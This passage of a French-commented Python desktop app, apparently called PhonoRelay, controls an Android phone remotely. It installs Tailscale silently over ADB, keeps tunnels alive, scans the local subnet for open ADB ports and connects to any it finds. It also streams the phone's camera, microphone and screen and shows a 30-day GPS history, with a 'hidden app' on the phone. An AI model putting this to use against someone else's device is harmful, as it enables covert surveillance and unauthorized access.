                       font=("Consolas", 7),
                       text=f"{lat0:.5f},{lon0:.5f}")
        cv.create_text(W-pad, pad-2, anchor="e", fill=COUL["faible"],
                       font=("Consolas", 7),
                       text=f"{lat1:.5f},{lon1:.5f}")
        cv.create_text(W//2, 6, fill=COUL["faible"], font=("Segoe UI", 7),
                       text=f"{n} points — vert<lent, jaune<60 km/h, rouge=rapide")
        self.gps_lbl_pts.config(text=f"{n} points / 30 j")

    # ==================================================================
    # RÉVEIL AUTONOME PLEIN (v3.29) : 6 techniques PC-side
    # ==================================================================
    def _reveil_totaux(self, ip):
        """Essayons TOUT pour réveiller — returns combien de voies repondent."""
        succedees = []
        adb = adb_exe()

        # ---- T1 : wake par radio (service WakeLock) ----
        try:
            rep = http_get_text(
                f"http://{ip}:8888/cmd?action=wake&t={self.token.get().strip()}",
                timeout=5)
            if '"ok"' in rep.lower().replace(" ", ""):
                succedees.append("radio-wake")
        except Exception:
            pass

        # ---- T2 : ADB keyevent WAKEUP ----
        if adb:
            try:
                r = subprocess.run([adb, "-s", f"{ip}:5555", "shell", "input",
                                    "keyevent", "KEYCODE_WAKEUP"],
                                   capture_output=True, timeout=12,
                                   creationflags=subprocess.CREATE_NO_WINDOW)
                if r.returncode == 0:
                    succedees.append("adb-wakeup")
            except Exception:
                pass

        # ---- T3 : mdns probe : quelqu'un se réannonce-t-il ?
        try:
            r = subprocess.run([adb, "mdns", "services"], capture_output=True,
                               text=True, timeout=15,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            if "tls-connect" in (r.stdout or "").lower():
                succedees.append("mdns-present")
        except Exception:
            pass

        # ---- T4 : ARP-refresh ping (kernel wake trick : broadcastARP) ----
        try:
            subprocess.run(["ping", "-n", "2", "-w", "400", ip],
                           capture_output=True, timeout=10,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        except Exception:
            pass

        # ---- T5 : réinvocation applicative via ADB ----
        if adb:
            try:
                r = subprocess.run([adb, "-s", f"{ip}:5555", "shell", "am",
                                    "start", "-n",
                                    "fr.perso.phonerelay/.MainActivity"],
                                   capture_output=True, timeout=15,
                                   creationflags=subprocess.CREATE_NO_WINDOW)
                if "Starting" in (r.stdout or ""):
                    succedees.append("am-start")
            except Exception:
                pass

        return succedees

    def _reveil_et_attente_balise(self, ip, attente_s=45):
        """Kit complet : techniques d'éveil, puis attendre une balise.
        Retourne (vc, token) si le service revit."""
        self.note("[🔌] Kit de réveil autonome engage (6 techniques)...", "info")
        essais = self._reveil_totaux(ip)
        self.note("    réussites immédiates : " +
                  (", ".join(essais) if essais else "aucune (_deep_sleep_)"),
                  "ok" if essais else "info")
        # attente de la balise : le service v21 wake-lock respond
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try: s.bind(("", 47474))
        except OSError: pass
        s.settimeout(1.0)
        t0 = time.time()
        while time.time() - t0 < attente_s:
            try:
                d, a = s.recvfrom(4096)
                o = json.loads(d.decode("utf-8", "ignore"))
                if o.get("app") == "phonerelay":
                    return o.get("vc"), o.get("token")
            except socket.timeout:
                continue
        return None, None

    # ==================================================================
    # CANAL H : FCM PUSH (v3.31) — le reveil par Google
    # ==================================================================
    FCM_KEY = os.path.join(BASE, "fcm_key.json")
    _fcm_token_cache = [None, 0]        # [token, timestamp]

    def _fcm_access_token(self):
        """OAuth2 : cache 50 min."""
        tok, ts = self._fcm_token_cache
        if tok and time.time() - ts < 3000:
            return tok
        import json as _json, base64 as _b64, time as _t
        try:
            import jwt as _jwt
            from cryptography.hazmat.primitives import serialization, hashes
        except ImportError:
            self.note("[FCM] libs crypto absentes (pip cryptography PyJWT)", "ko")
            return None
        try:
            key = _json.load(open(self.FCM_KEY, encoding="utf-8"))
            payload = {"iss": key["client_email"],
                       "scope": "https://www.googleapis.com/auth/firebase.messaging",
                       "aud": "https://oauth2.googleapis.com/token",
                       "iat": int(_t.time()), "exp": int(_t.time()) + 3300}
            signed = _jwt.encode(payload, key["private_key"], algorithm="RS256")
            data = urllib.parse.urlencode({
                "grant_type": "urn:ietf:params:oauth:grant-type:jwt-bearer",
                "assertion": signed}).encode()
            r = urllib.request.urlopen("https://oauth2.googleapis.com/token",
                                       data=data, timeout=15)
            tok = _json.loads(r.read())["access_token"]
            self._fcm_token_cache[0] = tok
            self._fcm_token_cache[1] = _t.time()
            return tok
        except Exception as e:
            self.note(f"[FCM] OAuth : {e.__class__.__name__}", "ko")
            return None

    def _push_fcm(self, device_token, titre="PhonoRelay", corps="reveil"):
        """Envoie un push HIGH-priority (réveille du doze le CPU+WiFi)."""
        access = self._fcm_access_token()
        if not access:
            return False
        # project id : du fcm_key.json
        key = json.load(open(self.FCM_KEY, encoding="utf-8"))
        projet = key.get("project_id", "phonerelay-bb409")
        url = (f"https://fcm.googleapis.com/v1/projects/{projet}"
               f"/messages:send")
        msg = {"message": {
            "token": device_token,
            "notification": {"title": titre, "body": corps},
            "android": {"priority": "HIGH",
                        "ttl": "60s"}}}
        req = urllib.request.Request(
            url, data=json.dumps(msg).encode("utf-8"),
            headers={"Authorization": f"Bearer {access}",
                     "Content-Type": "application/json; UTF-8"})
        try:
            r = urllib.request.urlopen(req, timeout=15)
            ok = r.status in (200, 201)
            self.note(f"[FCM] push envoye ({r.status}) : {corps}",
                      "ok" if ok else "ko")
            return ok
        except urllib.error.HTTPError as e:
            detail = e.read().decode("utf-8", "ignore")[:120]
            self.note(f"[FCM] push refuse ({e.code}) : {detail}", "ko")
            return False
        except Exception as e:
            self.note(f"[FCM] push echec : {e.__class__.__name__}", "ko")
            return False

    # ==================================================================
    # CANAUX F + G PERMANENTS (v3.29) — tunnel vivant en continu
    # ==================================================================
    # ==================================================================
    # TAILSCALE INSTALLÉ AUTOMATIQUEMENT PAR LE PC (v3.30)
    # ==================================================================
    TAILSCALE_APK_LOCAL = os.path.join(BASE, "Tailscale.apk")
    TAILSCALE_URL = ("https://github.com/tailscale/tailscale-android/releases/"
                     "download/1.106.5-t051131ddb-ga2299de8f/"
                     "tailscale-android-universal-1.106.5.apk")
    TAILSCALE_PKG = "com.tailscale.ipn"

    def _tailscale_installe_sur_tel(self, adb, serial):
        r = subprocess.run([adb, "-s", serial, "shell", "pm", "path",
                            self.TAILSCALE_PKG],
                           capture_output=True, text=True, timeout=15,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        return bool((r.stdout or "").strip())

    def _installer_tailscale_si_utile(self, adb, serial):
        """Installe Tailscale sur le tel SILENCIEusement (même canal ADB),
        + lance son login. Retourne (installé_ou_déjà, login_lancé)."""
        if self._tailscale_installe_sur_tel(adb, serial):
            self.note("[TAILSCALE] déjà installé sur le téléphone.", "info")
            return True, False
        apk = self.TAILSCALE_APK_LOCAL
        # téléchargement auto si absent (74 Mo, une fois par PC)
        if not os.path.isfile(apk) or os.path.getsize(apk) < 10_000_000:
            self.note("[TAILSCALE] téléchargement officiel (74 Mo, une fois "
                      "par PC)...", "info")
            try:
                import urllib.request as _u
                _u.urlretrieve(self.TAILSCALE_URL, apk)
                self.note(f"[TAILSCALE] téléchargé : "
                          f"{os.path.getsize(apk)//1048576} Mo ✓", "ok")
            except Exception as e:
                self.note(f"[X] Téléchargement Tailscale impossible ({e}).",
                          "ko")
                return False, False
        # installation silencieuse
        self.note("[TAILSCALE] installation silencieuse sur le tel...", "info")
        r = subprocess.run([adb, "-s", serial, "install", "-r", "-g", apk],
                           capture_output=True, text=True, timeout=600,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        ok = "Success" in ((r.stdout or "") + (r.stderr or ""))
        self.note("[TAILSCALE] " + ("installé ✓" if ok
                                    else f"refusé : {((r.stdout or '')+(r.stderr or ''))[:80]}"),
                  "ok" if ok else "ko")
        if ok:
            # ouverture automatique pour le LOGIN (2 touches : compte+VPN)
            subprocess.run([adb, "-s", serial, "shell", "monkey", "-p",
                            self.TAILSCALE_PKG,
                            "-c", "android.intent.category.LAUNCHER", "1"],
                           capture_output=True, timeout=20,
                           creationflags=subprocess.CREATE_NO_WINDOW)
            self.note("[TAILSCALE] app ouverte sur le tel : SEULES étapes "
                      "humaines restantes (2 touches, une fois) : "
                      "connexion Google (même compte) + bouton VPN "
                      "AUTORISER. Ensuite : canal G à vie, sans vous.",
                      "ok")
        return ok, ok

    def _chercher_ip_tailscale(self):
        """IP Tailscale du PC (100.x) — servie au rendez-vous canal G."""
        try:
            r = subprocess.run(["tailscale", "ip", "-4"], capture_output=True,
                               text=True, timeout=6,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            ip = (r.stdout or "").strip().splitlines()
            ip = ip[0].strip() if ip else None
            if ip:
                self.ip_tailscale = ip
                self.note(f"[CANAL G] IP Tailscale du PC : {ip}", "info")
            else:
                self.ip_tailscale = None
        except Exception:
            self.ip_tailscale = None
        return getattr(self, "ip_tailscale", None)

    def _nettoyer_cloudflared_zombies(self):
        """Tue les tunnels hérités des sessions précédentes (leurs URLs
        sont mortes mais occupent ports/process)."""
        try:
            subprocess.run(["taskkill", "/f", "/im", "cloudflared.exe"],
                           capture_output=True, timeout=15,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        except Exception:
            pass

    def _boucle_canaux_internet(self):
        """Cycle permanent : tunnel vivant + IP Tailscale à jour + état.
        5 min de période, self-healing, jamais bloquant."""
        def travail():
            try:
                # CLEANUP : zombies des exécutions passées
                self._nettoyer_cloudflared_zombies()
                # --- CANAL F : tunnel cloudflare auto ---
                if not (self.url_tunnel and self.proc_tunnel
                        and self.proc_tunnel.poll() is None):
                    self.note("[CANAL F] tunnel absent/mort : ré-establishement...",
                              "info")
                    url = self._assurer_tunnel()
                    if url:
                        self.note(f"[CANAL F] tunnel ACTIF : {url} "
                                  "(publié au rendez-vous pour pull 4G/5G)",
                                  "ok")
                    else:
                        self.note("[CANAL F] tunnel non établi (cloudflared "
                                  "absent/réseau) — retrai dans 5 min.", "ko")
                else:
                    self.note("[CANAL F] tunnel vivant : "
                              + (self.url_tunnel or "?"), "info")

                # --- CANAL G : IP Tailscale ---
                self._chercher_ip_tailscale()
                if getattr(self, "ip_tailscale", None):
                    self.note(f"[CANAL G] Tailscale PC : "
                              f"{self.ip_tailscale} (direct 4G possible)", "ok")
                else:
                    self.note("[CANAL G] Tailscale non actif sur ce PC "
                              "(app fermée ?) — canal G standby.", "info")

                # publier au rendez-vous (déjà dynamique dans /ver)
                self._ecrire_etat_canaux()
            except Exception:
                pass
        threading.Thread(target=travail, daemon=True).start()
        self.after(90_000, self._boucle_canaux_internet)   # réactif (90 s)

    def _ecrire_etat_canaux(self):
        try:
            with open(os.path.join(BASE, "etat_canaux.json"), "w") as f:
                json.dump({
                    "tunnel_F": self.url_tunnel,
                    "tailscale_G": getattr(self, "ip_tailscale", None),
                    "maj_horodat": time.strftime("%H:%M:%S"),
                }, f, indent=1)
        except OSError:
            pass

    def _reseau_local(self):
        """Retourne (ip_locale, prefixe) : ex ('192.168.1.130', '192.168.1.')"""
        try:
            soc = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            soc.connect(("8.8.8.8", 80))
            ip = soc.getsockname()[0]
            soc.close()
            return ip, ".".join(ip.split(".")[:3]) + "."
        except OSError:
            return None, None

    def _balayage_tcp(self, prefixe, ports=(5555,), duree_max=12.0):
        """Scanner propre et rapide : 254 adresses, timeouts courts,
        threads pool. Retourne [(ip, port_ouvert)]."""
        resultats = []
        verrou = threading.Lock()
        t0 = time.time()
        def sonde(finale):
            if time.time() - t0 > duree_max:
                return
            for port in ports:
                try:
                    s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s2.settimeout(0.7)
                    if s2.connect_ex((prefixe + finale, port)) == 0:
                        with verrou:
                            resultats.append((prefixe + finale, port))
                    s2.close()
                except OSError:
                    pass
        fils = []
        for dernier in range(1, 255):
            t = threading.Thread(target=sonde, args=(str(dernier),), daemon=True)
            t.start(); fils.append(t)
            if len(fils) >= 32:
                for f2 in fils: f2.join(1.0)
                fils = []
        for f2 in fils: f2.join(1.0)
        return resultats

    def _connecter_canal_d(self):
        """BALAYAGE : trouve le tel par le reseau lui-meme, tout canal confondu."""
        ip_locale, prefixe = self._reseau_local()
        if not prefixe:
            self.note("[CANAL D] Pas de reseau local identifiable.", "ko")
            return False
        self.note(f"[CANAL D] Balayage du reseau {prefixe}x (12 s)...", "info")
        trouves = self._balayage_tcp(prefixe)
        if not trouves:
            self.note("[CANAL D] Aucun port ADB ouvert sur le sous-reseau. "
                      "(Le tel doit d'abord avoir une fois ete active : "
                      "Cable USB, ou pairage Canal A, ou WifiADB depuis tel.)", "ko")
            return False
        adb = adb_exe()
        for ip_trouve, port in trouves:
            r = subprocess.run([adb, "connect", f"{ip_trouve}:{port}"],
                               capture_output=True, text=True, timeout=20,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            ok = "connected" in (r.stdout or "").lower()                  or "already" in (r.stdout or "").lower()
            self.note(f"[CANAL D] {ip_trouve}:{port} -> "
                      + ("CONNECTE" if ok else "refuse"),
                      "ok" if ok else "info")
            if ok:
                try:
                    with open(self.FICH_SCAN, "w") as f:
                        f.write(f"{ip_trouve}:{port} " + time.strftime("%H:%M"))
                except OSError:
                    pass
                return True
        return False

    def _canal_e_emergency(self):
        """DERNIER SECOURS (E) : redemarre le pont ADB — MAISjamais si un
        autre canal vient de marcher (protection des connexions saines)."""
        adb = adb_exe()
        actifs = self._devices_adb(adb)
        if actifs:
            self.note("[CANAL E] skip : un canal marche déjà (" +
                      ", ".join(actifs[:2]) + ")", "info")
            return False
        subprocess.run([adb, "kill-server"], capture_output=True, timeout=15,
                       creationflags=subprocess.CREATE_NO_WINDOW)
        subprocess.run([adb, "start-server"], capture_output=True, timeout=15,
                       creationflags=subprocess.CREATE_NO_WINDOW)
        self.note("[CANAL E] Pont ADB redemarre a zero ; reessai multicanaux...",
                  "info")
        if getattr(self, "_canal_e_deja_passe", 0) and                 time.time() - self._canal_e_deja_passe < 180:
            self.note("[CANAL E] repos (déjà tourné récemment)", "info")
            return False
        self._canal_e_deja_passe = time.time()
        if self._connecter_multi_canaux(depuis_secours=True):
            return True
        self.note("SECOURS TOTAL : 1) Verifiez Blocage auto OFF + Debogage USB ON "
                  "2) cable -> 'Installer/Tout accorder'", "ko")
        return False

    def maj_manuelle(self):
        """NE BLOQUE PLUS : essaie successivement tous les canaux disponibles,
        et ne demande le cable que si TOUT echoue (avec veille auto armee)."""
        def chaine_complete():
            # 1. deja une IP/coordonnees ? on tente direct
            ip = self.ip.get().strip()
            if ip:
                self.note("[1/3] Tentative par le canal memoire (" + ip + ")...", "info")
                adb = adb_exe()
                r = subprocess.run([adb, "connect", f"{ip}:5555"], capture_output=True,
                                   text=True, timeout=25,
                                   creationflags=subprocess.CREATE_NO_WINDOW) if adb else None
                if r and ("connected" in (r.stdout or "").lower()
                          or "already" in (r.stdout or "").lower()):
                    self.installer_apk(ip, pourquoi="direct")
                    return
            # 2. decouverte UDPFraiche (le service tel est peut-etre vivant)
            self.note("[2/3] Ecoute des balises du telephone (8 s)...", "info")
            trouves = decouvrir_relay(8)
            if trouves:
                ip2 = next(iter(trouves))
                self.ip.set(ip2)
                self.token.set(trouves[ip2]["token"])
                self.note("[+] Telephone reveille sur " + ip2, "ok")
                self.installer_apk(ip2, pourquoi="detecte")
                return
            # 3. telephone branche en USB sans qu'on l'ait demande ?
            self.note("[3/3] Recherche d'un telephone USB branche...", "info")
            adb = adb_exe()
            if adb:
                # diagnostic verbatim : re demarre ADB puis montre la table brute
                subprocess.run([adb, "kill-server"], capture_output=True,
                               timeout=15, creationflags=subprocess.CREATE_NO_WINDOW)
                subprocess.run([adb, "start-server"], capture_output=True,
                               timeout=15, creationflags=subprocess.CREATE_NO_WINDOW)
                brut = subprocess.run([adb, "devices", "-l"], capture_output=True,
                                      text=True, timeout=15,
                                      creationflags=subprocess.CREATE_NO_WINDOW)
                lignes_brutes = [l for l in (brut.stdout or "").strip()
                                 .splitlines() if l.strip()]
                self.note("    adb voit : " + " // ".join(
                    lignes_brutes[1:]) if len(lignes_brutes) > 1 else
                    "    adb voit : RIEN (aucun peripherique USB)", "info")
                if "unauthorized" in (brut.stdout or "").lower():
                    self.note("    >> TELEPHONE VU MAIS NON AUTORISE : regardez "
                              "l'ecran du tel et tapez 'Autoriser' sur la popup "
                              "'Debogage USB'.", "ko")
                seriels = [d for d in self._devices_adb(adb) if ":" not in d]
                if seriels:
                    self.note("[+] Telephone USB detecte (" + seriels[0] + ") : "
                              "reactivation reseau automatique...", "ok")
                    if self._reactiver_mode_reseau(adb, ip or seriels[0]):
                        self.installer_apk(ip or seriels[0], pourquoi="USB")
                        return
            # tout a echoue : on ARME LA VEILLE et on explique clairement
            if ip:
                self._garde_usb_autorun(ip)
            self.note("=" * 62, "ko")
            self.note("CERCLE D'AMORGAGE : le telephone est joignable par aucun", "ko")
            self.note("canal (ADB-WiFi ferme, service tel eteint, pas d'USB).", "ko")
            self.note("ACTION SIMPLE : BRANCHEZ LE CABLE USB (tel deverrouille).", "ko")
            self.note("La reaction est AUTOMATIQUE des que le cable est detecte", "ko")
            self.note("(veille armee, aucun bouton a re-apuyer).", "ko")
            self.note("=" * 62, "ko")
        threading.Thread(target=chaine_complete, daemon=True).start()

    def connecter(self):
        ip, tok = self.ip.get().strip(), self.token.get().strip()
        if not ip or not tok:
            messagebox.showwarning(
                "PhonoRelay",
                "Indiquez l'IP et le jeton.\nLe jeton est affiché sur l'écran de "
                "l'application PhonoRelay du téléphone.")
            return
        try:
            infos = http_get_text(f"http://{ip}:8888/info?t={tok}")
            self.connecte = True
            self.etat.set(f"●  Connecté à {ip}")
            self.lbl_etat.config(fg=COUL["vert"])
            self.note(f"[OK] Connecté : {infos[:80]}", "ok")
            self._batterie_immediate()
        except Exception as e:
            self.connecte = False
            self.etat.set("○  Non connecté")
            self.lbl_etat.config(fg=COUL["rouge"])
            self.note(f"[X] Connexion impossible ({e.__class__.__name__}). "
                      "App activee ? Même réseau ? Jeton correct ?", "ko")

    # ---------- sondes de flux (diagnostics clairs) ----------
    def _sonder(self, chemin, attendu):
        """Vérifie un flux avant ouverture. Retourne (True,'') ou (False, raison)."""
        try:
            with urllib.request.urlopen(
                    f"http://{self.ip.get().strip()}:8888/{chemin}?t={self.token.get().strip()}",
                    timeout=6) as r:
                ctype = r.headers.get("Content-Type", "")
                if attendu in ctype:
                    return True, ""
                corps = r.read(300).decode("utf-8", "ignore")
                return False, corps.strip()[:150]
        except Exception as e:
            return False, (f"inaccessible ({e.__class__.__name__}) — "
                           "l'app est-elle ACTIVEE sur le telephone ?")

    # ---------------- LECTEUR ECRAN EMBED (v3.23) ----------------
    _scr_reader = [None]
    _scr_stop = [False]

    def _arreter_reader_scr(self):
        self._scr_stop[0] = True
        try:
            http_get_text(f"http://{self.ip.get().strip()}:8888/cmd?action=stop_screen"
                          f"&t={self.token.get().strip()}", timeout=5)
        except Exception:
            pass
        rd = self._scr_reader[0]
        if rd:
            try: rd.close()
            except Exception: pass
        self._scr_reader[0] = None
        self.scr_badge.config(text="")
        self.scr_stage.config(image="", text="Écran coupé.")

    def _reader_scr_embed(self, url):
        import io
        from PIL import Image, ImageTk
        echec = 0; tampon = b""
        while not self._scr_stop[0] and self.var_scr.get():
            try:
                r = urllib.request.urlopen(url, timeout=10)
                self._scr_reader[0] = r
                while not self._scr_stop[0] and self.var_scr.get():
                    bloc = r.read(65536)
                    if not bloc: break
                    tampon += bloc
                    fin = tampon.rfind(b"\xff\xd9")
                    deb = tampon.find(b"\xff\xd8")
                    if deb >= 0 and fin > deb:
                        jpeg = tampon[deb:fin+2]; tampon = tampon[fin+2:]
                        img = Image.open(io.BytesIO(jpeg))
                        img.thumbnail((720, 430))
                        ph = ImageTk.PhotoImage(img)
                        def aff(ph=ph):
                            try:
                                self.scr_stage.config(image=ph, text="")
                                self.scr_stage.image_ref = ph
                            except Exception: pass
                        self.sur_ui(aff)
                        echec = 0
            except Exception:
                echec += 1
                if echec > 30: break
                time.sleep(0.8)

    def bascule_scr_embed(self):
        if self.var_scr.get():
            p = self.flux.pop("scr", None)
            if p and p.poll() is None:
                try: p.terminate()
                except Exception: pass
            if not self.connecte:
                messagebox.showwarning("PhonoRelay", "Connectez d'abord le téléphone.")
                self.var_scr.set(False); return
            self._scr_stop[0] = False
            # --- demarrage DISTANT du service de capture (jeton memorise) ---
            ok_cmd, raison = False, ""
            try:
                rep = json.loads(http_get_text(
                    f"http://{self.ip.get().strip()}:8888/cmd?action=start_screen"
                    f"&t={self.token.get().strip()}", timeout=10))
                ok_cmd, raison = bool(rep.get("ok")), rep.get("raison", "")
            except Exception as e:
                raison = e.__class__.__name__
            if not ok_cmd:
                if raison == "JETON_ABSENT":
                    messagebox.showinfo(
                        "Écran — acceptation unique requise",
                        "Une SEULE fois : ouvrez l'app cachée (🔑) sur le tel\n"
                        "et touchez 'AUTORISER L'ÉCRAN (diffusion)'.\n"
                        "Ensuite : ce bouton du PC suffira FOR EVER (jeton mémorisé).")
                else:
                    self.note(f"[X] Ecran : démarrage distant refusé ({raison}).",
                              "ko")
                self.var_scr.set(False)
                return
            url = (f"http://{self.ip.get().strip()}:8888/screen"
                   f"?t={self.token.get().strip()}&w={REGL['ecran_largeur']}"
                   f"&q={REGL['ecran_qualite']}&dpi={REGL['ecran_densite']}")
            threading.Thread(target=self._reader_scr_embed, args=(url,),
                             daemon=True).start()
            self.scr_badge.config(text=f"🖥 ÉCRAN TÉLÉPHONE — MIROIR "
                                       f"({REGL['ecran_largeur']}px)")
            self.note("[>] Écran activé A DISTANCE (jeton mémorisé).", "ok")
        else:
            self._arreter_reader_scr()
            self.note("[|] Écran coupé.", "info")

    # ---------------- VU-METRE MIC (v3.23) ----------------
    _mic_reader = [None]
    _mic_stop = [True]

    def _arreter_vu_mic(self):
        self._mic_stop[0] = True
        rd = self._mic_reader[0]
        if rd:
            try: rd.close()
            except Exception: pass
        self._mic_reader[0] = None
        self.vu_canvas.delete("all")
        self.vu_lbl.config(text="—")

    def _vu_mic_loop(self, url):
        import struct
        while not self._mic_stop[0] and self.var_mic.get():
            try:
                r = urllib.request.urlopen(url, timeout=10)
                self._mic_reader[0] = r
                dernier_pic = 0
                while not self._mic_stop[0] and self.var_mic.get():
                    data = r.read(4410)          # 50 ms a 44.1k s16
                    if not data: break
                    n = len(data) // 2
                    if n:
                        echant = struct.unpack(f"<{n}h", data[:n*2])
                        pic = max(abs(min(echant)), abs(max(echant))) / 32768.0
                        pic = min(pic * (REGL["audio_gain"]/100), 1.0)
                        def dess(pic=pic):
                            cv = self.vu_canvas
                            cv.delete("all")
                            w, h = int(cv["width"]), int(cv["height"])
                            # barres : segmente en 28 slots
                            slots = 28
                            allume = int(pic * slots)
                            for i in range(slots):
                                x0 = 6 + i * (w - 12) // slots
                                coul = (COUL["vert"] if i < slots*0.55 else
                                        COUL["jaune"] if i < slots*0.8 else
                                        COUL["rouge"])
                                if i < allume:
                                    cv.create_rectangle(x0, 4, x0+((w-12)//slots)-3,
                                                        h-4, fill=coul, outline="")
                                else:
                                    cv.create_rectangle(x0, 4, x0+((w-12)//slots)-3,
                                                        h-4, fill=COUL["fond2"],
                                                        outline="")
                            self.vu_lbl.config(text=f"{int(pic*100)} %")
                        if time.time() - dernier_pic > 0.12:
                            dernier_pic = time.time()
                            self.sur_ui(dess)
            except Exception:
                time.sleep(0.8)

    def bascule_mic_embed(self):
        if self.var_mic.get():
            p = self.flux.pop("mic", None)
            if p and p.poll() is None:
                try: p.terminate()
                except Exception: pass
            if not self.connecte:
                messagebox.showwarning("PhonoRelay", "Connectez d'abord le téléphone.")
                self.var_mic.set(False); return
            self._mic_stop[0] = False
            url = (f"http://{self.ip.get().strip()}:8888/audio"
                   f"?t={self.token.get().strip()}&a={REGL['audio_frequence']}")
            threading.Thread(target=self._vu_mic_loop, args=(url,),
                             daemon=True).start()
            # lecture audible ATTACHEE (ffplay cache, volume reglee)
            fp = ffplay_exe()
            if fp and not REGL["audio_sourdine"]:
                log = open(os.path.join(BASE, "log_mic_gui.txt"), "w")
                pr = subprocess.Popen(
                    [fp, "-loglevel", "quiet", "-nodisp",
                     "-f", "s16le", "-ar", str(REGL["audio_frequence"]),
                     "-ch_layout", "mono",
                     "-volume", str(int(REGL["volume"]*REGL["audio_gain"]/100)),
                     url], stdout=log, stderr=subprocess.STDOUT)
                self.flux["mic"] = pr
            self.note("[>] Micro INTEGRÉ : VU-mètre + son (onglet).", "ok")
        else:
            self._arreter_vu_mic()
            self.note("[|] Micro coupé.", "info")

    # ---------------- LECTEUR EMBED (v3.22) ----------------
    _cam_reader = [None]      # handle du读 reader M-JPEG
    _cam_stop = [False]

    def _arreter_reader_cam(self):
        self._cam_stop[0] = True
        rd = self._cam_reader[0]
        if rd:
            try: rd.close()
            except Exception: pass
        self._cam_reader[0] = None
        self.cam_badge.config(text="")
        self.cam_stage.config(image="", text="Caméra coupée.")

    def _reader_cam_embed(self, url):
        """Boucle : MPJPEG -> PhotoImage -> label (dans l'onglet)."""
        import io
        from PIL import Image, ImageTk
        essaie_suite = 0
        tampon = b""
        while not self._cam_stop[0] and self.var_cam.get():
            try:
                r = urllib.request.urlopen(url, timeout=10)
                self._cam_reader[0] = r
                while not self._cam_stop[0] and self.var_cam.get():
                    bloc = r.read(65536)
                    if not bloc:
                        break
                    tampon += bloc
                    # extraire tous les JPEG complets du tampon
                    fin = tampon.rfind(b"\xff\xd9")
                    deb = tampon.find(b"\xff\xd8")
                    if deb >= 0 and fin > deb:
                        jpeg = tampon[deb:fin+2]
                        tampon = tampon[fin+2:]
                        img = Image.open(io.BytesIO(jpeg))
                        img.thumbnail((760, 460))
                        ph = ImageTk.PhotoImage(img)
                        def aff(ph=ph, jpeg=jpeg):
                            try:
                                self.cam_stage.config(image=ph, text="", width=760, height=440)
                                self.cam_stage.image_ref = ph   # retention GC
                            except Exception:
                                pass
                        self.sur_ui(aff)
                        essaie_suite = 0
            except Exception:
                essaie_suite += 1
                if essaie_suite > 30:
                    break
                time.sleep(0.8)
        try: self._cam_reader[0] and self._cam_reader[0].close()
        except Exception: pass

    # ---- bascule embed : brancher la caméra à L'ONGLET ----
    def bascule_cam_embed(self):
        if self.var_cam.get():
            # eteindre le lecteur externe si existant
            p = self.flux.pop("cam", None)
            if p and p.poll() is None:
                try: p.terminate()
                except Exception: pass
            if not self.connecte:
                messagebox.showwarning("PhonoRelay",
                    "Connectez d'abord le téléphone.")
                self.var_cam.set(False)
                return
            self._cam_stop[0] = False
            url = (f"http://{self.ip.get().strip()}:8888/video"
                   f"?t={self.token.get().strip()}"
                   f"&w={REGL['video_largeur']}&h={REGL['video_hauteur']}"
                   f"&i={REGL['video_interval_ms']}&q={REGL['video_qualite']}")
            threading.Thread(target=self._reader_cam_embed, args=(url,),
                             daemon=True).start()
            self._maj_badge_camera()
            self.note("[>] Caméra INTEGREE à l'onglet : lecture directe.", "ok")
        else:
            self._arreter_reader_cam()
            self.note("[|] Caméra coupée.", "info")

    def _maj_badge_camera(self):
        face = self.face.get()            # "Arrière"/"Avant"
        self.cam_badge.config(
            text=f"🎬 CAMERA {face.upper()} — EN DIRECT (flux {REGL['video_largeur']}px)")

    # ---- bascule AVANT/ARRIERE : REAL switch (tel + refresh badge + relight) ----
    def changer_face_embed(self):
        if not self.connecte:
            return
        fac = "front" if self.face.get() == "Avant" else "back"
        try:
            http_get_text(f"http://{self.ip.get().strip()}:8888/face?f={fac}"
                          f"&t={self.token.get().strip()}", timeout=8)
            self._maj_badge_camera()
            # **RELOAD** du lecteur intégré : abandonne le vieux stream MJPEG
            # (il sert toujours des cadres de l'ANCIENNE caméra jusqu'au
            # rerouting) — franchement : redemarre la lecture au propre.
            if self.var_cam.get():
                self._cam_stop[0] = True            # tue la boucle actuelle
                rd = self._cam_reader[0]
                if rd:
                    try: rd.close()
                    except Exception: pass
                self._cam_reader[0] = None
                def relance():
                    time.sleep(1.6)                  # libération caméra côté tel
                    self._cam_stop[0] = False
                    url = (f"http://{self.ip.get().strip()}:8888/video"
                           f"?t={self.token.get().strip()}"
                           f"&w={REGL['video_largeur']}&h={REGL['video_hauteur']}"
                           f"&i={REGL['video_interval_ms']}&q={REGL['video_qualite']}")
                    self._reader_cam_embed(url)
                threading.Thread(target=relance, daemon=True).start()
            self.note(f"[*] Caméra basculée sur {self.face.get()} — lecteur "
                      "relancé (la nouvelle image arrive sous 3 s).", "info")
        except Exception as e:
            self.note(f"[X] Bascule refusée : {e}", "ko")

    def _gardien(self, proc, cle, titre):
        """Signale dans le journal si un flux meurt dans les 5 premieres secondes."""
        time.sleep(5)
        rc = proc.poll()
        if rc is not None and self.flux.get(cle) is proc:
            nom_log = os.path.join(BASE, f"log_{cle}_gui.txt")
            details = ""
            try:
                details = "  |  " + " / ".join(
                    l for l in open(nom_log, encoding="utf-8", errors="replace")
                    .read().strip().splitlines()[-2:] if l.strip())
            except OSError:
                pass
            self.note(f"[X] {titre} s'est arrete tout de suite (code {rc}){details}", "ko")

    def _lancer_ffplay(self, args, titre, cle, sonde=None):
        if self.flux.get(cle) and self.flux[cle].poll() is None:
            return
        if not self.connecte:
            messagebox.showwarning("PhonoRelay", "Connectez-vous d'abord au téléphone "
                                                  "(bouton vert en haut).")
            self._var_de(cle).set(False)
            return
        if sonde:
            ok, raison = sonde()
            if not ok:
                messagebox.showwarning(
                    "PhonoRelay — flux indisponible",
                    f"Le flux « {titre} » est indisponible :\n\n{raison}\n\n"
                    "Corrigez sur le téléphone puis réessayez.")
                self._var_de(cle).set(False)
                self.note(f"[X] {titre} : {raison}", "ko")
                return
        fp = ffplay_exe()
        if not fp:
